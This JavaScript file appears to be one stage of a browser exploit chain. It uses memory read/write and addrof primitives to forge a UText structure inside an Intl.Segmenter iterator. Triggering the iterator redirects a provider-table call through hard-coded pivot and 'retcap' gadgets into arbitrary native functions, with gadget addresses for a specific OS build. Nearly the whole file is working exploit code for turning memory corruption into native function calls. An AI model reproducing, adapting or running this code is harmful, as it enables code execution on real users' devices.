/* retcap_final.js -- standalone RESEARCH.md §1.3.4 page helper.
 *
 * Exposes:
 *   window.__ncRetcap(callee, opts?)      (always)
 *   window.sys.retcap(callee, opts?)      (when window.sys exists)
 *   window.NCSYS.retcap(callee, opts?)    (when NCSYS is a separate alias)
 *
 * Chain (24A437):
 *   site N/provider [Tb+0x20] = pivot 0x1eb3a9308+S -> 0x1a353425c+S
 *   pivot ldp x3,x0,[x0] -> x3=[ut]=retcap qword, x0=[ut+8]=P
 *   retcap 0x1ef1affa8+S -> 0x1d2b7ed30+S
 *          x19=P; x8=[P+0x10]; blraaz x8; str x0,[P+0x20]; return
 *
 * Modes:
 *   "raw"      retcap -> F(x0=P, x1=[ut+0x10], x2=1, x3=Q(retcap))
 *   "invoke"   retcap -> invoke(bit1=1, bit2=0) -> F(
 *                x0=P2+0x18, x1=[P2], x2=[P2+8], x3=[P2+0x10])
 *              P2+0x30 = B|2 (B=h+0x740; [B]=Q(F))
 *   "dispatch" retcap -> D-A(0x184191238) -> F(
 *                x0=[P2+8], x1=[ut+0x10], x2=[P2+0x30], x3=Q(F))
 *
 * callee may be a built-in name (e.g. "_getgid"), {slot, target},
 * [slot, target], or a slot BigInt with opts.target. Every slot qword is
 * gated live: (q & 0x7fffffffff) === target + S. The retcap/pivot (and
 * invoke/D-A when used) targets are also code-gated. Any mismatch returns
 * {e:"gate:..."} before a plant or call.
 *
 * Trigger (no warm-cache skip): a FRESH Intl.Segmenter iterator is created
 * and NOT pre-advanced; the UText fields are written with [ut+0x20]
 * (chunkNativeStart) LAST. On this Air page write64Any accepts 0, so start=0
 * is preferred and the first t.next() exits setNativeIndex without a
 * provider call, then _utext_next32 calls [pf+0x20] with x1=[ut+0x10].
 * If the zero start store is refused/dropped, mode "raw" falls back to an
 * exact start=1 (the first call then comes from setNativeIndex with x1=0;
 * pivot/retcap ignore x1, so this is safe for arg-ignoring callees such as
 * _getgid). "invoke"/"dispatch" require start=0 and fail closed otherwise.
 * Exactly ONE t.next() is called; there is no retry/loop.
 *
 * Allocates only fresh NCX.mk chunk/provider-table objects and a fresh
 * iterator; it never writes __pg.T/__pg.Tb, sys slots, registry globals or
 * shared pages. write64Any's IndexingHeader side effect stays inside the
 * fresh UText clone (same order as the live-proven REC-3 script).
 *
 * Result: {ok, ret:"0x...", retNum?, sentinelIntact, dispatched, xe, mode,
 *          trigger:"start0"|"start1", gates, P, h, u, ...}
 * ret is the raw 64-bit qword at [P+0x20] read as bits(C[228]).
 */
(function (root) {
  "use strict";
  var W = root || (typeof window !== "undefined" ? window : this);
  if (W && W.__ncRetcap && W.__ncRetcap.__ncRetcap === true) return;

  var M = 0x7fffffffffn;
  var U64 = 0xffffffffffffffffn;
  var SENT = 0xdeadbeefdeadbeefn;
  var FILL = 0x61002000210061n;
  var MAGIC = 0x345ad82cn;

  /* 24A437 unslid rows (add S per boot). */
  var G = {
    retcap: { slot: 0x1ef1affa8n, target: 0x1d2b7ed30n },
    pivot:  { slot: 0x1eb3a9308n, target: 0x1a353425cn },
    invoke: { slot: 0x1ebecba28n, target: 0x1abde7cd8n },
    DA:     { slot: 0x1e8fe5fc8n, target: 0x184191238n }
  };
  var CALLEES = {
    _getgid:  { slot: 0x271421dc0n, target: 0x237f0431cn },
    _getuid:  { slot: 0x271421dd8n, target: 0x237efdee8n },
    _geteuid: { slot: 0x1e84fc4a0n, target: 0x237efdb18n },
    _getegid: { slot: 0x271421db8n, target: 0x237efdd1cn },
    retcap:   G.retcap,
    pivot:    G.pivot,
    invoke:   G.invoke,
    DA:       G.DA
  };

  var RC_PFX = [
    0xa9be4ff4d503237fn,
    0x910043fda9017bfdn,
    0xf9400808aa0003f3n,
    0xf9001260d63f091fn,
    0xa8c24ff4a9417bfdn
  ];
  var RC_LAST_WORD = 0xd65f0fffn; /* retab, low 32 of qword 5 */
  var PIVOT_Q0 = 0xd61f087fa9400003n; /* ldp x3,x0,[x0]; braaz x3 */
  var INV_Q0 = 0xa9bd57f6d503237fn;   /* invoke dispatcher */
  var DA_Q0 = 0xb40000c8f9400008n;    /* D-A dispatcher */
  var XS = "a! ".repeat(200);

  function hx(v) {
    if (v == null) return null;
    try { return "0x" + BigInt(v).toString(16); }
    catch (e) { return null; }
  }
  function toBig(v) {
    if (v == null) return null;
    try {
      if (typeof v === "bigint") return v;
      if (typeof v === "number") return (isFinite(v) && Math.floor(v) === v) ? BigInt(v) : null;
      if (typeof v === "string") {
        var s = v.trim();
        if (/^0x[0-9a-fA-F]+$/.test(s) || /^[0-9]+$/.test(s)) return BigInt(s);
        return null;
      }
      return null;
    } catch (e) { return null; }
  }
  function optArg(opts, name, dflt) {
    var v;
    if (opts && opts[name] != null) v = opts[name];
    else if (opts && opts.args && opts.args[name] != null) v = opts.args[name];
    else v = dflt;
    v = toBig(v);
    if (v == null || v < 0n || v > U64) return null;
    return v;
  }
  /* byte-safe aligned qword reader: works for 4-mod-8 targets (pivot) */
  function qAt(R, a) {
    try {
      a = BigInt(a);
      var rem = a & 7n, base = a - rem;
      if (rem === 0n) return R(base);
      var lo = R(base), hi = R(base + 8n);
      if (lo == null || hi == null) return null;
      var sh = rem * 8n;
      return ((lo >> sh) | (hi << (64n - sh))) & U64;
    } catch (e) { return null; }
  }
  function gateSlot(R, S, slot, target) {
    var live = slot + S, want = target + S;
    var w = null;
    try { w = R(live); } catch (e) { w = null; }
    var masked = (w == null) ? null : (w & M);
    return { slot: slot, live: hx(live), qword: w, q: w,
             masked: masked, target: hx(target), want: hx(want),
             ok: w != null && masked === want };
  }
  function gateRetcapCode(R, S, target) {
    var qs = [], i, ok = true;
    for (i = 0; i < 6; i++) {
      var w = null;
      try { w = R(target + 8n * BigInt(i)); } catch (e) { w = null; }
      qs.push(w);
      if (i < RC_PFX.length) { if (w !== RC_PFX[i]) ok = false; }
      else if (w == null || (w & 0xffffffffn) !== RC_LAST_WORD) ok = false;
    }
    return { ok: ok, q: qs.map(hx) };
  }
  function resolveCallee(callee, opts) {
    var c = callee, slot = null, target = null;
    if (typeof c === "string") {
      if (!CALLEES[c]) return { e: "callee", note: "unknown name " + c };
      slot = CALLEES[c].slot; target = CALLEES[c].target;
    } else if (Object.prototype.toString.call(c) === "[object Array]" && c.length >= 2) {
      slot = toBig(c[0]); target = toBig(c[1]);
    } else if (c && typeof c === "object") {
      slot = toBig(c.slot); target = toBig(c.target != null ? c.target : c.tgt);
    } else {
      slot = toBig(c);
      if (opts && opts.target != null) target = toBig(opts.target);
    }
    if (slot == null || target == null) return { e: "callee", note: "need {slot,target} or a known callee name + target" };
    if (slot < 0n || target < 0n || slot > U64 || target > U64) return { e: "callee" };
    return { slot: slot, target: target };
  }

  function retcap(callee, opts) {
    opts = opts || {};
    var R, A, X, pg, S, pf, f, bits, V, mk;
    try {
      R = W.__rr;
      A = W.addrof;
      X = W.NCX;
      pg = W.__pg;
      if (!pg || pg.g !== 1) return { e: "gate" };
      if (typeof R !== "function" || typeof A !== "function" || !X ||
          typeof X.f !== "function" || typeof X.bits !== "function" ||
          typeof X.V !== "function" || typeof X.mk !== "function")
        return { e: "noprim" };
      S = toBig(pg.S);
      pf = toBig(pg.pf);
      if (S == null || pf == null) return { e: "pg" };
      f = X.f; bits = X.bits; V = X.V; mk = X.mk;
    } catch (e) { return { e: "init", m: String(e && e.message || e).slice(0, 100) }; }

    var mode = opts.mode == null ? "raw" : String(opts.mode);
    if (mode !== "raw" && mode !== "invoke" && mode !== "dispatch")
      return { e: "mode" };
    var cr = resolveCallee(callee, opts);
    if (cr.e) return cr;

    try {
      /* ---- 1. live gates (read-only, before any alloc/write) ------------ */
      var gRc = gateSlot(R, S, G.retcap.slot, G.retcap.target);
      if (!gRc.ok) return { e: "gate:retcap", gate: gRc };
      var rcC = gateRetcapCode(R, S, gRc.masked);
      if (!rcC.ok) return { e: "gate:retcap-code", gate: gRc, code: rcC };
      var gPv = gateSlot(R, S, G.pivot.slot, G.pivot.target);
      if (!gPv.ok) return { e: "gate:pivot", gate: gPv };
      var pvC = qAt(R, G.pivot.target + S);
      if (pvC !== PIVOT_Q0) return { e: "gate:pivot-code", code: hx(pvC) };
      var gCal = gateSlot(R, S, cr.slot, cr.target);
      if (!gCal.ok) return { e: "gate:callee", gate: gCal };
      if (opts.code0 != null) {
        var c0 = toBig(opts.code0);
        if (c0 == null || qAt(R, cr.target + S) !== c0)
          return { e: "gate:callee-code", code: hx(qAt(R, cr.target + S)) };
      }
      var gInv = null, gDA = null;
      if (mode === "invoke") {
        gInv = gateSlot(R, S, G.invoke.slot, G.invoke.target);
        if (!gInv.ok) return { e: "gate:invoke", gate: gInv };
        var ivC = qAt(R, G.invoke.target + S);
        if (ivC !== INV_Q0) return { e: "gate:invoke-code", code: hx(ivC) };
      }
      if (mode === "dispatch") {
        gDA = gateSlot(R, S, G.DA.slot, G.DA.target);
        if (!gDA.ok) return { e: "gate:DA", gate: gDA };
        var daC = qAt(R, G.DA.target + S);
        if (daC !== DA_Q0) return { e: "gate:DA-code", code: hx(daC) };
      }

      /* ---- 2. arguments ------------------------------------------------ */
      var x1Arg = null, x0Arg = 0n, x2Arg = 0n, i1 = 0n, i2 = 0n, i3 = 0n;
      if (mode === "raw" || mode === "dispatch") {
        x1Arg = optArg(opts, "x1", 1n);
        if (x1Arg == null || x1Arg === 0n) return { e: "x1zero" };
      }
      if (mode === "dispatch") {
        x0Arg = optArg(opts, "x0", 0n);
        x2Arg = optArg(opts, "x2", 0n);
        if (x0Arg == null || x2Arg == null) return { e: "arg" };
      }
      if (mode === "invoke") {
        i1 = optArg(opts, "x1", 0n);
        i2 = optArg(opts, "x2", 0n);
        i3 = optArg(opts, "x3", 0n);
        if (i1 == null || i2 == null || i3 == null) return { e: "arg" };
      }

      /* ---- 3. fresh chunk + provider table (never pg.T / pg.Tb) -------- */
      var C = mk(1024), T2 = mk(24);
      var h = R(A(C) + 8n), Tb = R(A(T2) + 8n);
      if (h == null || Tb == null || (h & 7n) !== 0n || (Tb & 7n) !== 0n)
        return { e: "alloc" };
      C.fill(f(FILL));
      var nl = R(pf + 0x18n), tq, ti;
      if (nl == null) nl = 0n;
      for (ti = 0; ti < 14; ti++) {
        tq = R(pf + 8n * BigInt(ti));
        if (tq == null) tq = nl;
        if (tq == null) return { e: "ftab", i: ti };
        T2[ti] = f(tq);
        if (typeof T2[ti] !== "number" || bits(T2[ti]) !== tq)
          return { e: "ftabw", i: ti };
      }
      /* T[4] = access slot -> pivot; this makes site N call the pivot */
      T2[4] = f(gPv.q);
      if (typeof T2[4] !== "number" || bits(T2[4]) !== gPv.q ||
          R(Tb + 0x20n) !== gPv.q)
        return { e: "ftab4" };

      var P = h + 0x700n, B = h + 0x740n, P2 = h + 0x800n;
      function put(off, v) { /* direct double-array store, exact bits */
        v = BigInt(v) & U64;
        var idx = Number(off >> 3n);
        C[idx] = f(v);
        return typeof C[idx] === "number" && bits(C[idx]) === v;
      }
      /* P+0x20 sentinel (index 228) */
      if (!put(0x720n, SENT)) return { e: "sent" };
      if (!put(0x700n, 0n) || !put(0x708n, 0n) || !put(0x718n, 0n))
        return { e: "pzero" };

      var selector = null, calleeCellOff = null;
      if (mode === "raw") {
        if (!put(0x710n, gCal.q)) return { e: "calleeCell" };
      } else if (mode === "invoke") {
        /* P (retcap x0) holds invoke's callee qword at +0x10 */
        if (!put(0x710n, gInv.q)) return { e: "invokeCell" };
        /* B = h+0x740 holds the target callee qword; selector = B|2 */
        if (!put(0x740n, gCal.q)) return { e: "bcell" };
        if (!put(0x800n, i1) || !put(0x808n, i2) || !put(0x810n, i3) ||
            !put(0x818n, 0n) || !put(0x820n, 0n))
          return { e: "p2" };
        selector = B | 2n; /* bit1=1, bit2=0: x0=P2+0x18, clean retab */
        if (!put(0x830n, selector)) return { e: "selector" };
        calleeCellOff = 0x740n;
      } else { /* dispatch: retcap -> D-A -> F */
        if (!put(0x700n, P2)) return { e: "pzero" };
        if (!put(0x710n, gDA.q)) return { e: "daCell" };
        if (!put(0x808n, x0Arg) || !put(0x810n, gCal.q) ||
            !put(0x830n, x2Arg) || !put(0x800n, 0n) || !put(0x818n, 0n))
          return { e: "p2" };
      }

      /* ---- 4. fresh iterator (NEVER pre-advanced) ---------------------- */
      var g = new Intl.Segmenter("en", { granularity: "sentence" }).segment(XS);
      var t = g[Symbol.iterator]();
      var itc = A(t);
      var rb = R(itc + 0x10n);
      if (rb == null || rb === 0n) return { e: "rb" };
      var u = rb + 0x88n;
      var mag = R(u);
      if (mag == null || (mag & 0xffffffffn) !== MAGIC)
        return { e: "magic", u: hx(u), m: hx(mag) };

      /* ---- 5. UText plant. High-to-low, then u+0x20 LAST. ----------------
         The live-proven REC-3 order is kept; u+0x08/u+0x00 are written
         descending after u+0x10 so the next store's header side effect
         cannot clamp the previous cell. */
      var limitArg = (mode === "invoke") ? P2 : x1Arg;
      var r = 1;
      r &= V(u + 0x18n, 0x1000000000000n);
      r &= V(u + 0x28n, 0x8000000100000000n);
      r &= V(u + 0x30n, h);
      r &= V(u + 0x38n, Tb);
      r &= V(u + 0x70n, 1n);
      r &= V(u + 0x10n, limitArg);
      r &= V(u + 0x08n, P);
      r &= V(u + 0x00n, gRc.q);
      if (r !== 1) return { e: "plant", at: "fields", u: hx(u) };

      /* start preference: 0 (Air live-proven) last; raw fallback 1. */
      var start = null;
      var v0 = 0;
      try { v0 = V(u + 0x20n, 0n); } catch (e0) { v0 = 0; }
      if (v0 === 1 && R(u + 0x20n) === 0n) start = 0;
      else if (mode === "raw" && opts.requireZeroStart !== true) {
        var v1 = 0;
        try { v1 = V(u + 0x20n, 1n); } catch (e1) { v1 = 0; }
        if (v1 === 1 && R(u + 0x20n) === 1n) start = 1;
      }
      if (start == null)
        return { e: "start0", note: "write64Any could not stage chunkNativeStart=" +
                 (mode === "raw" ? "0 or 1" : "0") + "; no trigger" };

      var u0 = R(u), u8 = R(u + 0x08n), u10 = R(u + 0x10n),
          u20 = R(u + 0x20n), u28 = R(u + 0x28n), u30 = R(u + 0x30n),
          u38 = R(u + 0x38n), u70 = R(u + 0x70n);
      var plantOk = (u0 === gRc.q) && (u8 === P) && (u10 === limitArg) &&
                    (u20 === BigInt(start)) &&
                    (u28 != null && (u28 >> 32n) === 0x80000001n) &&
                    (u30 === h) && (u38 === Tb) && (u70 === 1n) &&
                    R(Tb + 0x20n) === gPv.q;
      if (!plantOk)
        return { e: "plant", at: "readback", u: hx(u), trigger: "start" + start,
                 u0: hx(u0), u8: hx(u8), u10: hx(u10), u20: hx(u20),
                 u28: hx(u28), u30: hx(u30), u38: hx(u38), u70: hx(u70),
                 t4: hx(R(Tb + 0x20n)) };

      /* ---- 6. ONE trigger, no loop, no retry --------------------------- */
      var xe = "";
      try { t.next(); } catch (x) {
        xe = String(x && x.message || x).slice(0, 120);
      }
      var c228 = C[228];
      var ret = (typeof c228 === "number") ? bits(c228) : null;
      if (ret == null)
        return { e: "ret", note: "C[228] is not a double", xe: xe, P: hx(P) };
      var exp = null;
      if (opts.expect != null) {
        exp = toBig(opts.expect);
        if (exp == null) return { e: "expect" };
      }
      var sentinelIntact = (ret === SENT);
      var dispatched = !sentinelIntact;
      var ok = dispatched && xe === "" && (exp == null || ret === exp);
      var out = {
        ok: ok,
        ret: hx(ret),
        sentinelIntact: sentinelIntact,
        dispatched: dispatched,
        xe: xe,
        mode: mode,
        trigger: "start" + start,
        want: (exp == null) ? null : hx(exp),
        P: hx(P), h: hx(h), u: hx(u),
        C226: hx(bits(C[226])), C228: hx(ret),
        gates: {
          retcap: { slot: hx(gRc.live), qword: hx(gRc.q), target: hx(gRc.masked) },
          pivot: { slot: hx(G.pivot.slot + S), target: hx(G.pivot.target + S) },
          callee: { slot: hx(cr.slot + S), qword: hx(gCal.q),
                    target: hx(cr.target + S) }
        }
      };
      if (mode === "invoke") out.selector = hx(selector);
      if (mode === "dispatch") {
        out.args = { x0: hx(x0Arg), x1: hx(x1Arg), x2: hx(x2Arg) };
      } else if (mode === "raw") {
        out.x1 = hx(x1Arg);
      }
      if (ret <= BigInt(Number.MAX_SAFE_INTEGER))
        out.retNum = Number(ret);
      if (exp != null && ret !== exp) out.e = "mismatch";
      return out;
    } catch (e) {
      return { e: "throw", m: String(e && e.message || e).slice(0, 160) };
    }
  }

  retcap.__ncRetcap = true;
  retcap.doc = "sys.retcap(callee, opts?) -> {ok, ret, retNum?, sentinelIntact, " +
    "dispatched, xe, mode, trigger, gates}. callee: '_getgid' or {slot,target}; " +
    "opts.mode: raw|invoke|dispatch; opts.x0/x1/x2/x3; opts.expect; " +
    "opts.requireZeroStart. Fresh iterator, no pre-advance, ONE next().";
  W.__ncRetcap = retcap;
  if (W.sys && typeof W.sys === "object") {
    try { W.sys.retcap = retcap; } catch (e) {}
    try {
      if (typeof W.sys.help === "function") {
        var hp = W.sys.help();
        if (hp && typeof hp === "object" && !hp.retcap) hp.retcap = retcap.doc;
      }
    } catch (e2) {}
  }
  if (W.NCSYS && W.NCSYS !== W.sys && typeof W.NCSYS === "object") {
    try { W.NCSYS.retcap = retcap; } catch (e3) {}
  }
})(typeof window !== "undefined" ? window : this);
